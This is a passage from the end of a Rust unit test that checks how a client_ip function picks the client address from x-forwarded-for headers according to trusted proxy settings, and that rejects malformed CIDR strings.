        assert_eq!(client_ip(Some("10.9.9.9".parse().unwrap()), &r, &real), "203.0.113.78");
        // no such header from a declared setter: back to the safe default
        let r = req(&[("x-forwarded-for", "198.51.100.1")]);
        assert_eq!(client_ip(Some("10.9.9.9".parse().unwrap()), &r, &real), "198.51.100.1");
        assert!(Cidr::parse("10.0.0.0/8 nonsense").is_none() && Cidr::parse("10.0.0.0/8 cf extra").is_none());
    }
}
